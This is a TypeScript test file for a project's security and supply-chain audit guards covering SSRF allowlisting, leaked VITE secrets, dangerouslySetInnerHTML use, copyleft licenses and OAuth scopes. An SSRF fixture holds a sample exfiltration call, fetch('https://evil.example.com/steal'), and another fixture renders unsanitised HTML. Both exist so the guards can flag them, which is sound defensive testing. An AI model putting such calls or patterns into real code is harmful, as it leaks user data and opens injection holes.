import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  auditBackendSsrfAllowlist,
  auditClientViteSecretExposure,
  auditDangerouslySetInnerHtmlKatexOnly,
  auditLeastPrivilegeGoogleOAuth,
  auditPermissiveDependencyLicenses,
  runSecuritySupplyChainGuards,
} from './securitySupplyChainAudit.ts';

const REPO_ROOT = path.resolve(import.meta.dirname, '..', '..');

function withTempRepo(files: Record<string, string>, fn: (root: string) => void): void {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-guards-'));
  try {
    for (const [rel, content] of Object.entries(files)) {
      const fullPath = path.join(tmpDir, rel);
      fs.mkdirSync(path.dirname(fullPath), { recursive: true });
      fs.writeFileSync(fullPath, content, 'utf8');
    }
    fn(tmpDir);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
}

test('live repo passes all 4 security & supply-chain guards', () => {
  const issues = runSecuritySupplyChainGuards(REPO_ROOT);
  assert.deepEqual(issues, []);
});

test('SSRF guard flags non-allowlisted outbound host and dynamic fetch(url)', () => {
  withTempRepo(
    {
      'server/routes/badProxy.ts': `export async function proxy(url: string) {
        await fetch('https://evil.example.com/steal');
        return fetch(url);
      }`,
      'worker/goodProxy.ts': `export async function ok() {
        return fetch('https://api.chess.com/pub/player/hikaru/games/archives');
      }`,
    },
    (root) => {
      const issues = auditBackendSsrfAllowlist(root);
      assert.equal(issues.length >= 2, true);
      assert.equal(
        issues.some((m) => m.includes('evil.example.com')),
        true
      );
      assert.equal(
        issues.some((m) => m.includes('dynamic')),
        true
      );
      assert.equal(
        issues.some((m) => m.includes('goodProxy.ts')),
        false
      );
    }
  );
});

test('VITE_* secret guard flags secret-bearing env names and ignores safe public keys', () => {
  withTempRepo(
    {
      'src/config/bad.ts': `export const s = import.meta.env.VITE_SERVICE_ROLE_KEY;
        export const k = import.meta.env.VITE_SUPABASE_ANON_KEY;`,
      'src/config/good.ts': `export const u = import.meta.env.VITE_SUPABASE_URL;`,
    },
    (root) => {
      const issues = auditClientViteSecretExposure(root);
      assert.equal(issues.length, 1);
      assert.match(issues[0], /VITE_SERVICE_ROLE_KEY/);
    }
  );
});

test('dangerouslySetInnerHTML guard allows KaTeX renderers and blocks other components', () => {
  withTempRepo(
    {
      'src/components/BadHtml.tsx': `export function BadHtml({ html }: { html: string }) {
        return <div dangerouslySetInnerHTML={{ __html: html }} />;
      }`,
      'src/components/math/MathFormula.tsx': `import katex from 'katex';
        export function MathFormula() {
          const html = katex.renderToString('x');
          return <span dangerouslySetInnerHTML={{ __html: html }} />;
        }`,
    },
    (root) => {
      const issues = auditDangerouslySetInnerHtmlKatexOnly(root);
      assert.equal(issues.length, 1);
      assert.match(issues[0], /BadHtml\.tsx/);
    }
  );
});

test('license guard flags GPL/AGPL production dependencies and accepts MIT', () => {
  withTempRepo(
    {
      'package.json': JSON.stringify({
        dependencies: {
          'mit-pkg': '1.0.0',
          'gpl-pkg': '1.0.0',
          'agpl-pkg': '1.0.0',
        },
      }),
      'node_modules/mit-pkg/package.json': JSON.stringify({ license: 'MIT' }),
      'node_modules/gpl-pkg/package.json': JSON.stringify({ license: 'GPL-3.0-only' }),
      'node_modules/agpl-pkg/package.json': JSON.stringify({ license: 'AGPL-3.0-or-later' }),
    },
    (root) => {
      const issues = auditPermissiveDependencyLicenses(root);
      assert.equal(issues.length, 2);
      assert.equal(issues.some((m) => m.includes('gpl-pkg')), true);
      assert.equal(issues.some((m) => m.includes('agpl-pkg')), true);
      assert.equal(issues.some((m) => m.includes('mit-pkg')), false);
    }
  );
});

test('OAuth least-privilege guard flags includeCalendarScope: true and !== false defaults', () => {
  withTempRepo(
    {
      'src/utils/storage/supabaseCloudAdapter.ts': `export const a = {
        async signInWithGoogleAccount() {
          return prepare({ includeCalendarScope: true });
        },
      };`,
      'src/utils/storage/supabaseRestPrimitives.ts': `export function buildSupabaseGoogleOAuthUrl(params: { includeCalendarScope?: boolean }) {
        if (params.includeCalendarScope !== false) { return 'scopes'; }
        return '';
      }`,
    },
    (root) => {
      const issues = auditLeastPrivilegeGoogleOAuth(root);
      assert.equal(issues.length, 2);
      assert.equal(issues.some((m) => m.includes('supabaseCloudAdapter.ts')), true);
      assert.equal(issues.some((m) => m.includes('supabaseRestPrimitives.ts')), true);
    }
  );
});
